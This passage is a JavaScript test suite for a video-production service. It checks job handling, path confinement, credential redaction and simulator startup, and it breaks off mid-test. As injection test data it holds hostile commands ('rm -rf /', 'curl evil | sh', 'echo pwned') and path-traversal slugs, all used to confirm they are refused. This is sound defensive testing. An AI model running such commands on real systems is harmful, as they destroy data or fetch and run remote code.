const test = require("node:test");
const assert = require("node:assert/strict");
const fs = require("node:fs");
const os = require("node:os");
const path = require("node:path");
const { EventEmitter } = require("node:events");
const { execFileSync } = require("node:child_process");
const {
  VideoService,
  VideoStudioSettings,
  readTomlTable,
  repoKeyFromRemote,
} = require("../src/video-service.cjs");
const { createVideoEngine, childEnv, devEngineBin, ENGINE_ARGS, voiceEnv } = require("../src/video-engine.cjs");

const TOKEN = "synthetic-ditto-id-token-0123456789abcdef";

function tmp(t) {
  const dir = fs.realpathSync(fs.mkdtempSync(path.join(os.tmpdir(), "video-studio-")));
  t.after(() => fs.rmSync(dir, { recursive: true, force: true }));
  return dir;
}

function git(cwd, ...args) {
  return execFileSync("git", ["-C", cwd, ...args], {
    env: { ...process.env, GIT_AUTHOR_NAME: "t", GIT_AUTHOR_EMAIL: "t@example.com", GIT_COMMITTER_NAME: "t", GIT_COMMITTER_EMAIL: "t@example.com" },
  }).toString();
}

function makeRepo(root, { config } = {}) {
  const dir = path.join(root, "checkout");
  fs.mkdirSync(dir);
  git(dir, "init", "-q");
  git(dir, "remote", "add", "origin", "https://github.com/example-org/demo-app.git");
  if (config) {
    fs.mkdirSync(path.join(dir, ".ditto"));
    fs.writeFileSync(path.join(dir, ".ditto", "config.toml"), config);
    git(dir, "add", ".ditto/config.toml");
    git(dir, "commit", "-qm", "config");
  }
  return dir;
}

function deferred() {
  let resolve, reject;
  const promise = new Promise((res, rej) => {
    resolve = res;
    reject = rej;
  });
  return { promise, resolve, reject };
}

// The engine's delivery stages as the real CLI reports them: files in
// <work>/out named after the cut.
const DELIVERY_STAGES = {
  thumbnail: async ({ work }) => {
    const out = path.join(work, "out");
    fs.mkdirSync(out, { recursive: true });
    const landscape = path.join(out, "launch-thumb.jpg");
    const portrait = path.join(out, "launch-thumb-9x16.jpg");
    fs.writeFileSync(landscape, "jpeg-16x9");
    fs.writeFileSync(portrait, "jpeg-9x16");
    return { t: 1, scene: "s1", landscape, portrait };
  },
  reframe: async ({ work, aspect }) => {
    const tag = aspect === "9:16" ? "9x16" : "1x1";
    const out = path.join(work, "out");
    const mp4 = path.join(out, `launch-${tag}.mp4`);
    const srt = path.join(out, `launch-${tag}.srt`);
    fs.writeFileSync(mp4, `mp4-${tag}`);
    fs.writeFileSync(srt, "1\n00:00:00,000 --> 00:00:01,000\nHi\n");
    return { aspect, mp4, srt, width: 1080, height: 1920, durationSec: 1, moves: 2, warnings: [] };
  },
};

function fakeEngine(handlers = {}) {
  handlers = { ...DELIVERY_STAGES, ...handlers };
  const calls = [];
  return {
    calls,
    missing: handlers.missing || (() => null),
    engine: (op, options, ctx = {}) => {
      calls.push({ op, options, ctx });
      return handlers[op] ? handlers[op](options, ctx) : Promise.resolve({});
    },
    omnisynthRender: handlers.omnisynthRender || (async () => ({ output: { lufs: -16, durationSec: 2 } })),
    shrinkJpeg: async (_input, output) => output,
  };
}

function fakePolicy() {
  const log = [];
  let stopped = false;
  return {
    log,
    stop: () => (stopped = true),
    status: () => ({ localStopped: stopped }),
    appendLog: (entry) => log.push(JSON.parse(JSON.stringify(entry))),
  };
}

async function service(t, options = {}) {
  const root = tmp(t);
  const repo = makeRepo(root, { config: options.config });
  const settings = new VideoStudioSettings({ userDataDir: path.join(root, "userData") });
  settings.setEnabled(options.enabled !== false);
  if (options.register !== false) await settings.addRepo(repo);
  const policy = fakePolicy();
  const svc = new VideoService({
    settings,
    workRoot: path.join(root, "studio"),
    engine: options.engine || fakeEngine(),
    localPolicy: policy,
    inlineWaitMs: options.inlineWaitMs ?? 20,
    jobLimitMs: options.jobLimitMs,
    spawnImpl: options.spawnImpl,
    killImpl: options.killImpl || (() => {}),
    fetchImpl: options.fetchImpl,
    simReadyMs: options.simReadyMs,
    quickCallMs: options.quickCallMs,
    ...(options.maxRunningJobs ? { maxRunningJobs: options.maxRunningJobs } : {}),
  });
  t.after(() => svc.close());
  return { svc, repo, root, settings, policy };
}

const structured = (result) => result.structuredContent;

// A video project whose narration uses the billed ditto TTS provider.
function dittoVoice(svc, slug = "launch") {
  const dir = path.join(svc.settings.resolveRepo("example-org/demo-app"), ".ditto", "videos", slug);
  fs.mkdirSync(dir, { recursive: true });
  fs.writeFileSync(path.join(dir, "video.json"), JSON.stringify({ tts: { provider: "ditto", voiceId: "v" } }));
}

function seedCut(svc, slug = "launch") {
  const dir = path.join(svc.workRoot, "example-org", "demo-app", slug, "out");
  fs.mkdirSync(dir, { recursive: true });
  fs.writeFileSync(path.join(dir, `${slug}.mp4`), "mp4");
  fs.writeFileSync(path.join(dir, `${slug}.srt`), "1\n00:00:00,000 --> 00:00:01,000\nHi\n");
  return dir;
}

test("settings derive the repo key from origin and persist the opt-in", async (t) => {
  const { settings, repo } = await service(t);
  assert.deepEqual(settings.status().repos, [{ key: "example-org/demo-app", path: repo }]);
  const reloaded = new VideoStudioSettings({ file: settings.file });
  assert.equal(reloaded.status().enabled, true);
  assert.equal(reloaded.resolveRepo("example-org/demo-app"), repo);
  assert.equal(repoKeyFromRemote("git@github.com:a-b/c.d.git"), "a-b/c.d");
  assert.equal(repoKeyFromRemote("https://github.com/a/.."), null);
});

test("Video Studio is off by default and refuses calls", async (t) => {
  const root = tmp(t);
  const settings = new VideoStudioSettings({ userDataDir: root });
  assert.equal(settings.status().enabled, false);
  const svc = new VideoService({ settings, workRoot: path.join(root, "w"), engine: fakeEngine() });
  assert.equal(svc.enabled, false);
  const result = await svc.call("video_cut_qa", { slug: "launch" });
  assert.equal(result.isError, true);
  assert.equal(structured(result).code, "video_studio_disabled");
});

test("a local STOP refuses video tools", async (t) => {
  const { svc, policy } = await service(t);
  policy.stop();
  assert.equal(svc.enabled, false);
  const result = await svc.call("video_cut_qa", { slug: "launch" });
  assert.equal(structured(result).code, "local_stopped");
});

test("job tools are idempotent by (tool, slug, hash(args + inputs))", async (t) => {
  const gate = deferred();
  const engine = fakeEngine({
    build: async (options) => {
      await gate.promise;
      fs.mkdirSync(path.join(options.work, "out"), { recursive: true });
      fs.writeFileSync(path.join(options.work, "out", "launch.mp4"), "x");
      fs.writeFileSync(path.join(options.work, "out", "launch.srt"), "x");
      return { mp4: "out/launch.mp4", srt: "out/launch.srt", durationSec: 61, lufs: -16 };
    },
  });
  const { svc } = await service(t, { engine });
  const first = structured(await svc.call("video_cut_build", { slug: "launch" }));
  assert.equal(first.state, "running");
  assert.match(first.jobId, /^job_[a-f0-9]{32}$/);
  // The retry after computer_unknown_outcome attaches to the running job.
  const retry = structured(await svc.call("video_cut_build", { slug: "launch", computer: "Studio Mac" }));
  assert.equal(retry.jobId, first.jobId);
  assert.equal(engine.calls.filter((c) => c.op === "build").length, 1);
  // Different arguments are a different job.
  const audio = structured(await svc.call("video_cut_build", { slug: "launch", audioOnly: true }));
  assert.notEqual(audio.jobId, first.jobId);
  gate.resolve();
  const done = structured(await svc.call("video_job_status", { jobId: first.jobId, waitSec: 5 }));
  assert.equal(done.state, "succeeded");
  assert.deepEqual(done.result, { mp4: "out/launch.mp4", srt: "out/launch.srt", durationSec: 61, lufs: -16 });
  // A finished job with unchanged inputs is returned, not rerun.
  const again = structured(await svc.call("video_cut_build", { slug: "launch" }));
  assert.equal(again.jobId, first.jobId);
  assert.equal(again.state, "succeeded");
  assert.equal(engine.calls.filter((c) => c.op === "build" && !c.options.audioOnly).length, 1);
});

test("a changed project input starts a new job; a failed job can be retried", async (t) => {
  let fails = true;
  const engine = fakeEngine({
    qa: async () => ({}),
    record: async () => {
      if (fails) throw Object.assign(new Error("boom"), { code: "video_tool_failed" });
      return { events: 3, durationSec: 9, locatorFailures: [] };
    },
  });
  const { svc, repo } = await service(t, {
    engine,
    spawnImpl: () => fakeChild(),
    fetchImpl: async () => ({ ok: true, status: 200 }),
    config: '[simulator]\nserve = "bun run serve"\n',
  });
  const sim = structured(await svc.call("video_sim_start", { repo: "example-org/demo-app" }));
  assert.match(sim.simId, /^sim_/);
  const failed = await svc.call("video_scene_record", { slug: "launch", simId: sim.simId });
  assert.equal(failed.isError, true);
  fails = false;
  const ok = structured(await svc.call("video_scene_record", { slug: "launch", simId: sim.simId }));
  assert.equal(ok.state, "succeeded");
  assert.notEqual(ok.jobId, structured(failed).jobId);
  fs.writeFileSync(path.join(repo, ".ditto", "videos", "launch", "video.json"), "{}");
  const changed = structured(await svc.call("video_scene_record", { slug: "launch", simId: sim.simId }));
  assert.notEqual(changed.jobId, ok.jobId);
});

test("new simulator state or a new recording starts a new job", async (t) => {
  const engine = fakeEngine({
    // The real engine appends each stateful op to the simulator's journal.
    simControl: async (options) => {
      fs.appendFileSync(options.journal, `${JSON.stringify({ op: options.op, args: {} })}\n`);
      return { ok: true };
    },
    record: async (options) => {
      const dir = path.join(options.work, "rec", "s1");
      fs.mkdirSync(dir, { recursive: true });
      fs.writeFileSync(path.join(dir, "frames.json"), JSON.stringify({ at: Date.now(), n: Math.random() }));
      fs.writeFileSync(path.join(dir, "events.json"), "[]");
      return { events: 0, durationSec: 1, locatorFailures: [] };
    },
    build: async () => ({ mp4: "out/launch.mp4", srt: "out/launch.srt" }),
  });
  const { svc } = await service(t, {
    engine,
    spawnImpl: () => fakeChild(),
    fetchImpl: async () => ({ ok: true, status: 200 }),
    config: '[simulator]\nserve = "bun run serve"\n',
  });
  const { simId } = structured(await svc.call("video_sim_start", { repo: "example-org/demo-app" }));
  const first = await jobOutcome(svc, structured(await svc.call("video_scene_record", { slug: "launch", simId })));
  const built = await jobOutcome(svc, structured(await svc.call("video_cut_build", { slug: "launch" })));
  // Turning a flag off after a recording must record again with it.
  await svc.call("video_sim_control", { simId, op: "setFlags", args: { beta: false } });
  const second = await jobOutcome(svc, structured(await svc.call("video_scene_record", { slug: "launch", simId })));
  assert.notEqual(second.jobId, first.jobId);
  assert.equal(engine.calls.filter((c) => c.op === "record").length, 2);
  // The build after that new recording is a new build too.
  const rebuilt = await jobOutcome(svc, structured(await svc.call("video_cut_build", { slug: "launch" })));
  assert.notEqual(rebuilt.jobId, built.jobId);
  assert.equal(engine.calls.filter((c) => c.op === "build").length, 2);
});

test("a new recording, narration, music or sfx file starts a new build", async (t) => {
  const engine = fakeEngine({
    chrome: async () => ({}),
    build: async ({ work }) => {
      fs.mkdirSync(path.join(work, "out"), { recursive: true });
      fs.writeFileSync(path.join(work, "out", "a.mp4"), "x");
      fs.writeFileSync(path.join(work, "out", "a.srt"), "x");
      return { mp4: "out/a.mp4", srt: "out/a.srt" };
    },
  });
  const { svc } = await service(t, { engine });
  const first = structured(await svc.call("video_cut_build", { slug: "launch" }));
  assert.equal(first.state, "succeeded");
  assert.equal(structured(await svc.call("video_cut_build", { slug: "launch" })).jobId, first.jobId);
  const work = path.join(svc.workRoot, "example-org", "demo-app", "launch");
  let previous = first.jobId;
  for (const file of ["rec/s1/frames.json", "audio/vo/s1.wav", "music/track.wav", "sfx/chime_1.wav"]) {
    fs.mkdirSync(path.dirname(path.join(work, file)), { recursive: true });
    fs.writeFileSync(path.join(work, file), file);
    const next = structured(await svc.call("video_cut_build", { slug: "launch" }));
    assert.notEqual(next.jobId, previous, `${file} did not start a new build`);
    previous = next.jobId;
  }
  // Build outputs are not inputs.
  fs.writeFileSync(path.join(work, "out", "a.mp4"), "xy");
  assert.equal(structured(await svc.call("video_cut_build", { slug: "launch" })).jobId, previous);
});

test("a build on changed inputs replaces the one still running; it never runs twice at once", async (t) => {
  let active = 0;
  let most = 0;
  const engine = fakeEngine({
    build: (_options, ctx) => {
      active += 1;
      most = Math.max(most, active);
      return new Promise((_resolve, reject) =>
        ctx.signal.addEventListener("abort", () => {
          active -= 1;
          reject(new Error("aborted"));
        }),
      );
    },
  });
  const { svc } = await service(t, { engine });
  const first = structured(await svc.call("video_cut_build", { slug: "launch" }));
  assert.equal(first.state, "running");
  // The same inputs attach to the running build.
  assert.equal(structured(await svc.call("video_cut_build", { slug: "launch" })).jobId, first.jobId);
  const work = path.join(svc.workRoot, "example-org", "demo-app", "launch");
  fs.mkdirSync(path.join(work, "rec", "s1"), { recursive: true });
  fs.writeFileSync(path.join(work, "rec", "s1", "frames.json"), "[]");
  const second = structured(await svc.call("video_cut_build", { slug: "launch" }));
  assert.notEqual(second.jobId, first.jobId);
  const old = structured(await svc.call("video_job_status", { jobId: first.jobId }));
  assert.equal(old.state, "cancelled");
  assert.equal(old.error.code, "video_job_superseded");
  assert.equal(structured(await svc.call("video_job_status", { jobId: second.jobId })).state, "running");
  assert.equal(most, 1);
  svc.cancelAll("test_done");
});

test("full and audio-only builds queue in one lane; a newer build replaces only its own mode", async (t) => {
  let active = 0;
  let most = 0;
  const engine = fakeEngine({
    build: (_options, ctx) => {
      active += 1;
      most = Math.max(most, active);
      return new Promise((_resolve, reject) => {
        // Stop asynchronously, so a queued build really waits.
        const stop = () =>
          setTimeout(() => {
            active -= 1;
            reject(new Error("aborted"));
          }, 5);
        if (ctx.signal.aborted) stop();
        else ctx.signal.addEventListener("abort", stop);
      });
    },
  });
  const sleep = (ms) => new Promise((resolve) => setTimeout(resolve, ms));
  const status = async (jobId) => structured(await svc.call("video_job_status", { jobId })).state;
  const { svc } = await service(t, { engine });
  const full = structured(await svc.call("video_cut_build", { slug: "launch" }));
  assert.equal(full.state, "running");
  // An audio-only build is queued behind the running full build: the call
  // returns at once, the full build is not cancelled, and only one runs.
  const audio = structured(await svc.call("video_cut_build", { slug: "launch", audioOnly: true }));
  assert.notEqual(audio.jobId, full.jobId);
  assert.equal(audio.state, "running");
  assert.equal(await status(full.jobId), "running");
  await sleep(20);
  assert.equal(engine.calls.filter((c) => c.op === "build").length, 1);
  // New inputs: concurrent full and audio-only builds each replace their own
  // mode and queue in order, so builds never overlap.
  const work = path.join(svc.workRoot, "example-org", "demo-app", "launch");
  fs.mkdirSync(path.join(work, "rec", "s1"), { recursive: true });
  fs.writeFileSync(path.join(work, "rec", "s1", "frames.json"), "[]");
  const [a, b] = await Promise.all([
    svc.call("video_cut_build", { slug: "launch" }),
    svc.call("video_cut_build", { slug: "launch", audioOnly: true }),
  ]);
  assert.equal(await status(full.jobId), "cancelled");
  assert.equal(await status(audio.jobId), "cancelled");
  assert.equal(await status(structured(a).jobId), "running");
  assert.equal(await status(structured(b).jobId), "running");
  await sleep(50);
  assert.equal(active, 1);
  assert.equal(most, 1);
  svc.cancelAll("test_done");
});

test("a queued build takes no running slot, and its time limit starts when it runs", async (t) => {
  const gate = deferred();
  const engine = fakeEngine({
    build: async (options) => {
      await gate.promise;
      fs.mkdirSync(path.join(options.work, "out"), { recursive: true });
      fs.writeFileSync(path.join(options.work, "out", "a.mp4"), "x");
      fs.writeFileSync(path.join(options.work, "out", "a.srt"), "x");
      return { mp4: "out/a.mp4", srt: "out/a.srt" };
    },
  });
  // Two running slots and a 60 ms job limit.
  const { svc } = await service(t, { engine, jobLimitMs: 60, maxRunningJobs: 2 });
  const status = async (jobId) => structured(await svc.call("video_job_status", { jobId }));
  const full = structured(await svc.call("video_cut_build", { slug: "launch" }));
  const audio = structured(await svc.call("video_cut_build", { slug: "launch", audioOnly: true }));
  assert.equal(audio.state, "running");
  // The queued audio-only build leaves the second slot free.
  const other = structured(await svc.call("video_music_render", { slug: "launch", strudel: "s('bd')" }));
  assert.notEqual(other.error?.code, "video_job_busy");
  // The full build hits its own limit; the queued one only starts afterwards
  // and gets a fresh limit, so it is still going right after its start.
  // Long-poll the full build until it ends (video_job_status returns on the
  // terminal state), instead of sleeping past its limit.
  const ended = structured(await svc.call("video_job_status", { jobId: full.jobId, waitSec: 5 }));
  assert.equal(ended.state, "cancelled");
  assert.equal((await status(audio.jobId)).state, "running");
  gate.resolve();
  svc.cancelAll("test_done");
});

test("video_job_status long-polls up to 60 s and returns on the terminal state", async (t) => {
  const gate = deferred();
  const engine = fakeEngine({
    build: async () => {
      await gate.promise;
      return {};
    },
  });
  const { svc } = await service(t, { engine });
  const { jobId } = structured(await svc.call("video_cut_build", { slug: "launch" }));
  const instant = structured(await svc.call("video_job_status", { jobId }));
  assert.equal(instant.state, "running");
  const started = Date.now();
  setTimeout(() => gate.resolve(), 150);
  // waitSec above 60 is clamped, not an error; it still wakes on completion.
  const status = structured(await svc.call("video_job_status", { jobId, waitSec: 600 }));
  assert.ok(Date.now() - started < 5000);
  // The engine wrote no files, so this job fails on its result check.
  assert.equal(status.state, "failed");
  assert.equal(status.error.code, "video_tool_failed");
  const unknown = await svc.call("video_job_status", { jobId: "job_" + "0".repeat(32) });
  assert.equal(structured(unknown).code, "video_job_not_found");
});

test("cancelAll and the 30 minute limit cancel running jobs and abort the engine", async (t) => {
  let seenSignal;
  const engine = fakeEngine({
    build: (_options, ctx) => {
      seenSignal = ctx.signal;
      return new Promise((_resolve, reject) => ctx.signal.addEventListener("abort", () => reject(new Error("aborted"))));
    },
  });
  const { svc } = await service(t, { engine });
  const { jobId } = structured(await svc.call("video_cut_build", { slug: "launch" }));
  svc.cancelAll("local_stop");
  const status = structured(await svc.call("video_job_status", { jobId }));
  assert.equal(status.state, "cancelled");
  assert.match(status.error.message, /local_stop/);
  assert.equal(seenSignal.aborted, true);

  const limited = await service(t, { engine, jobLimitMs: 30 });
  const job = structured(await limited.svc.call("video_cut_build", { slug: "launch" }));
  const timedOut = structured(await limited.svc.call("video_job_status", { jobId: job.jobId, waitSec: 2 }));
  assert.equal(timedOut.state, "cancelled");
  assert.equal(timedOut.error.code, "video_job_timeout");
});

test("an account switch or sign-out cancels the previous account's jobs", async (t) => {
  const engine = fakeEngine({
    build: (_options, ctx) =>
      new Promise((_resolve, reject) => ctx.signal.addEventListener("abort", () => reject(new Error("aborted")))),
  });
  const { svc } = await service(t, { engine });
  svc.setAccount("user-a");
  const first = structured(await svc.call("video_cut_build", { slug: "launch" }));
  // Re-linking the same account keeps the job running.
  svc.setAccount("user-a");
  assert.equal(structured(await svc.call("video_job_status", { jobId: first.jobId })).state, "running");
  svc.setAccount("user-b");
  const switched = structured(await svc.call("video_job_status", { jobId: first.jobId }));
  assert.equal(switched.state, "cancelled");
  assert.match(switched.error.message, /account_changed/);

  const second = structured(await svc.call("video_cut_build", { slug: "launch", audioOnly: true }));
  svc.setAccount(null);
  assert.equal(structured(await svc.call("video_job_status", { jobId: second.jobId })).state, "cancelled");
});

test("path confinement: slugs, unregistered repos, traversal and symlinks", async (t) => {
  const { svc, repo, root } = await service(t);
  for (const slug of ["../launch", "Launch", "a/b", "-x", "", "a".repeat(65), ".."]) {
    const result = await svc.call("video_cut_qa", { slug });
    assert.equal(structured(result).code, "video_invalid_slug", slug);
  }
  for (const repoKey of ["other/repo", "../..", "example-org/demo-app/../x", "/etc"]) {
    const result = await svc.call("video_sim_start", { repo: repoKey });
    assert.equal(structured(result).code, "video_repo_not_registered", repoKey);
  }
  const scene = await svc.call("video_scene_write", { slug: "launch", scene: "../escape", steps: [{}] });
  assert.equal(structured(scene).code, "video_invalid_slug");
  // A checked-in symlink cannot redirect writes out of the checkout.
  const outside = path.join(root, "outside");
  fs.mkdirSync(outside);
  fs.mkdirSync(path.join(repo, ".ditto"), { recursive: true });
  fs.symlinkSync(outside, path.join(repo, ".ditto", "videos"));
  const linked = await svc.call("video_cut_qa", { slug: "launch" });
  assert.equal(structured(linked).code, "video_path_refused");
  assert.deepEqual(fs.readdirSync(outside), []);
});

test("an engine result outside the project is refused", async (t) => {
  const engine = fakeEngine({ sceneCompile: async () => ({ file: "/etc/hosts" }) });
  const { svc, repo } = await service(t, { engine });
  const result = await svc.call("video_scene_write", { slug: "launch", scene: "intro", steps: [{ type: "hold" }] });
  assert.equal(structured(result).code, "video_path_refused");
  const engineOk = fakeEngine({
    sceneCompile: async (options) => {
      const file = path.join(options.project, "scenes", `${options.scene}.record.ts`);
      fs.mkdirSync(path.dirname(file), { recursive: true });
      fs.writeFileSync(file, "// compiled");
      return { file };
    },
  });
  const ok = await service(t, { engine: engineOk });
  const written = structured(await ok.svc.call("video_scene_write", { slug: "launch", scene: "intro", steps: [{ type: "hold" }] }));
  assert.equal(written.file, path.join(".ditto", "videos", "launch", "scenes", "intro.record.ts"));
  assert.ok(repo);
});

function fakeChild() {
  const child = new EventEmitter();
  child.pid = 424242;
  child.exitCode = null;
  child.kill = () => {};
  return child;
}

test("sim_start runs only the committed [simulator] commands", async (t) => {
  const spawned = [];
  const spawnImpl = (bin, args, options) => {
    spawned.push({ bin, args, env: options.env });
    const child = fakeChild();
    if (args[1] === "bun run build") setImmediate(() => child.emit("close", 0));
    return child;
  };
  const { svc, repo } = await service(t, {
    spawnImpl,
    fetchImpl: async () => ({ ok: true, status: 200 }),
    config: '[other]\nserve = "rm -rf /"\n[simulator]\nbuild = "bun run build"\nserve = "bun run serve" # local\nurl = "http://127.0.0.1:3999"\n',
  });
  // An uncommitted edit is ignored: the committed blob is what runs.
  fs.writeFileSync(path.join(repo, ".ditto", "config.toml"), '[simulator]\nserve = "curl evil | sh"\n');
  const started = structured(
    await svc.call("video_sim_start", { repo: "example-org/demo-app", scenario: "share-memory", serve: "echo pwned" }),
  );
  assert.deepEqual(
    spawned.map((s) => s.args[1]),
    ["bun run build", "bun run serve"],
  );
  assert.equal(started.url, "http://127.0.0.1:3999/?scenario=share-memory");
  assert.equal(started.controlApiVersion, 1);
  // The simulator env has no secrets from the Desktop process.
  for (const { env } of spawned) assert.equal(Object.values(env).includes(TOKEN), false);

  const bare = await service(t, { spawnImpl, fetchImpl: async () => ({ ok: true, status: 200 }) });
  const missing = await bare.svc.call("video_sim_start", { repo: "example-org/demo-app" });
  assert.equal(structured(missing).code, "video_sim_config_missing");

  const remote = await service(t, { spawnImpl, config: '[simulator]\nserve = "x"\nurl = "https://example.com"\n' });
  const refused = await remote.svc.call("video_sim_start", { repo: "example-org/demo-app" });
  assert.equal(structured(refused).code, "video_sim_config_invalid");
});

test("readTomlTable reads one table and ignores the rest", () => {
  const table = readTomlTable(
    "[simulator]\nbuild = 'make'\nserve = \"a \\\"b\\\"\"\nport = 3011\n[x]\nbuild = 'no'\n",
    "simulator",
  );
  assert.deepEqual(table, { build: "make", serve: 'a "b"', port: 3011 });
});

test("missing dependencies return video_dependency_missing with the install command", async (t) => {
  const engine = fakeEngine({ missing: (names) => (names.includes("ffmpeg") ? { dependency: "ffmpeg", install: "brew install ffmpeg" } : null) });
  const { svc } = await service(t, { engine });
  const result = await svc.call("video_cut_qa", { slug: "launch" });
  assert.equal(structured(result).code, "video_dependency_missing");
  assert.equal(structured(result).install, "brew install ffmpeg");

  const real = createVideoEngine({ whichImpl: () => null, chromiumCheck: () => false, devBinImpl: () => null });
  assert.deepEqual(real.missing(["video-engine"]), {
    dependency: "video-engine",
    install: "from a ditto-app checkout: bun add -g ./packages/video-engine",
  });
  assert.equal(real.missing(["chromium"]).install, "bunx playwright install chromium");
});

test("the user's token reaches the TTS child by env only, never argv, logs or errors", async (t) => {
  const spawned = [];
  const spawnImpl = (bin, args, options) => {
    spawned.push({ bin, args, env: options.env });
    const child = fakeChild();
    child.stdout = new EventEmitter();
    child.stderr = new EventEmitter();
    setImmediate(() => {
      // A misbehaving engine echoes the token; the error must not carry it.
      child.stderr.emit("data", `auth failed for ${TOKEN}\n`);
      child.emit("close", 1);
    });
    return child;
  };
  const engine = createVideoEngine({
    whichImpl: (bin) => `/usr/local/bin/${bin}`,
    chromiumCheck: () => true,
    spawnImpl,
    env: { PATH: "/usr/bin", HOME: os.homedir(), DITTO_SECRET_FROM_PARENT: "parent-secret" },
  });
  const { svc, policy } = await service(t, { engine });
  svc.setCredentials({ token: TOKEN, apiBase: "https://api.heyditto.ai" });
  dittoVoice(svc);
  const result = await svc.call("video_voice_render", { slug: "launch" });
  const status = result.structuredContent.jobId
    ? structured(await svc.call("video_job_status", { jobId: result.structuredContent.jobId, waitSec: 5 }))
    : structured(result);
  const text = JSON.stringify(status);
  assert.equal(text.includes(TOKEN), false);
  assert.match(text, /\[redacted\]/);
  assert.equal(spawned.length, 1);
  assert.equal(spawned[0].args.some((arg) => arg.includes(TOKEN)), false);
  assert.equal(spawned[0].env.DITTO_TOKEN, TOKEN);
  assert.equal(spawned[0].env.DITTO_API_BASE, "https://api.heyditto.ai");
  assert.deepEqual(spawned[0].args.slice(0, 2), ["tts", fs.realpathSync(path.join(spawned[0].args[1]))]);
  assert.equal(spawned[0].env.DITTO_SECRET_FROM_PARENT, undefined);
  assert.equal(JSON.stringify(policy.log).includes(TOKEN), false);
  assert.equal(JSON.stringify(svc.status()).includes(TOKEN), false);
  // No engine command line can carry a token: argv builders take none.
  assert.equal(JSON.stringify(ENGINE_ARGS.voice({ project: "p", work: "w" })).includes("token"), false);
  assert.deepEqual(Object.keys(voiceEnv({ token: "t", apiBase: "b" })), ["DITTO_TOKEN", "DITTO_API_BASE"]);
  assert.equal(childEnv({}, { SECRET: TOKEN, PATH: "/bin" }).SECRET, undefined);
});

test("video_deliver uploads the slug's MP4 and SRT to the Library and returns artifact ids", async (t) => {
  const requests = [];
  const fetchImpl = async (url, init) => {
    const body = JSON.parse(init.body);
    requests.push({ url: String(url), auth: init.headers.Authorization, body });
    if (body.contentType === "application/x-subrip") return { ok: false, status: 400, json: async () => ({}) };
    return { ok: true, status: 201, json: async () => ({ id: body.path.endsWith(".mp4") ? "art-mp4" : "art-srt" }) };
  };
  const { svc } = await service(t, { fetchImpl });
  const args = { slug: "launch", title: "Launch", thumbnail: false };
  const noCut = await svc.call("video_deliver", args);
  assert.equal(structured(noCut).code, "video_input_missing");
  seedCut(svc);
  const signedOut = await svc.call("video_deliver", args);
  assert.equal(structured(signedOut).code, "video_auth_required");
  svc.setCredentials({ token: TOKEN, apiBase: "https://api.heyditto.ai" });
  const done = structured(await svc.call("video_deliver", args));
  assert.equal(done.state, "succeeded");
  assert.equal(done.mp4ArtifactId, "art-mp4");
  assert.equal(done.srtArtifactId, "art-srt");
  assert.equal(requests[0].url, "https://api.heyditto.ai/api/v5/agents/main/artifacts");
  assert.equal(requests[0].body.contentType, "video/mp4");
  assert.equal(Buffer.from(requests[0].body.contentBase64, "base64").toString(), "mp4");
  assert.equal(requests[2].body.path, "videos/launch/launch.srt.md");
  // An older backend refused application/x-subrip with 400: the captions fell back to text.
  assert.equal(requests[1].body.path, "videos/launch/launch.srt");
  // Re-delivering the same cut attaches to the finished job.
  const again = structured(await svc.call("video_deliver", args));
  assert.equal(again.jobId, done.jobId);
  assert.equal(requests.length, 3);
});

test("the catalog lists every contract tool with observe/act hints", () => {
  const { CATALOG } = require("../src/video-service.cjs");
  assert.deepEqual(
    CATALOG.map((tool) => tool.name),
    [
      "video_sim_start",
      "video_sim_stop",
      "video_sim_snapshot",
      "video_sim_control",
      "video_scene_write",
      "video_manifest_update",
      "video_scene_record",
      "video_voice_render",
      "video_voice_list",
      "video_music_render",
      "video_cut_build",
      "video_cut_inspect",
      "video_cut_qa",
      "video_post_copy",
      "video_deliver",
      "video_job_status",
    ],
  );
  const observe = CATALOG.filter((tool) => tool.annotations.readOnlyHint).map((tool) => tool.name);
  assert.deepEqual(observe, [
    "video_sim_snapshot",
    "video_voice_list",
    "video_cut_inspect",
    "video_cut_qa",
    "video_job_status",
  ]);
});

test("video_voice_list lists voices through the engine without the user's token", async (t) => {
  const providers = [{ id: "kokoro", where: "local", available: true, voices: [{ id: "af_heart" }] }];
  const engine = fakeEngine({ voices: async () => ({ providers }) });
  const { svc } = await service(t, { engine });
  const listed = structured(await svc.call("video_voice_list", { provider: "kokoro", language: "en-US" }));
  assert.deepEqual(listed, { providers });
  const call = engine.calls.find((c) => c.op === "voices");
  assert.deepEqual(call.options, { provider: "kokoro", language: "en-US" });
  assert.equal(call.ctx.extraEnv, undefined);
  assert.equal(call.ctx.secrets, undefined);
  for (const bad of [{ provider: "openai" }, { language: "en US" }])
    assert.equal(structured(await svc.call("video_voice_list", bad)).code, "video_invalid_arguments");
  const { ENGINE_ARGS } = require("../src/video-engine.cjs");
  assert.deepEqual(ENGINE_ARGS.voices({ provider: "google", language: "en-US" }), [
    "voices",
    "--provider",
    "google",
    "--language",
    "en-US",
  ]);
  assert.deepEqual(ENGINE_ARGS.voices({}), ["voices"]);
});

// A job's result: inline when it finished quickly, else from video_job_status.
async function jobOutcome(svc, started) {
  const status =
    started.state === "running"
      ? structured(await svc.call("video_job_status", { jobId: started.jobId, waitSec: 5 }))
      : started;
  return status.result ?? status;
}

// ---- delivery: narrow cuts, thumbnails, post copy ----------------------------

const COPY = {
  slug: "launch",
  title: "Bulk invoicing in Ledgerly",
  short: "Send every overdue invoice in one go, from the invoices list.",
  long: "Select the overdue invoices, choose Send, and Ledgerly emails each customer their own invoice.",
  hashtags: ["invoicing", "#Ledgerly", "#invoicing"],
};

test("video_post_copy stores plain copy in the work dir and refuses em-dashes and hype", async (t) => {
  const { svc } = await service(t);
  const saved = structured(await svc.call("video_post_copy", COPY));
  assert.equal(saved.file, path.join("out", "post-copy.json"));
  assert.deepEqual(saved.hashtags, ["#invoicing", "#Ledgerly"]);
  const file = path.join(svc.workRoot, "example-org", "demo-app", "launch", "out", "post-copy.json");
  assert.deepEqual(JSON.parse(fs.readFileSync(file, "utf8")), {
    title: COPY.title,
    short: COPY.short,
    long: COPY.long,
    hashtags: ["#invoicing", "#Ledgerly"],
  });
  for (const [patch, code, pattern] of [
    [{ short: "One click — every invoice." }, "video_post_copy_style", /em-dash/],
    [{ short: "One click -- every invoice." }, "video_post_copy_style", /em-dash/],
    [{ long: "A game-changing way to bill." }, "video_post_copy_style", /game-changing/],
    [{ title: "Seamless invoicing" }, "video_post_copy_style", /seamless/],
    [{ short: "Done!!" }, "video_post_copy_style", /exclamation/],
    [{ short: "x".repeat(281) }, "video_invalid_arguments", /280/],
    [{ title: "  " }, "video_invalid_arguments", /title/],
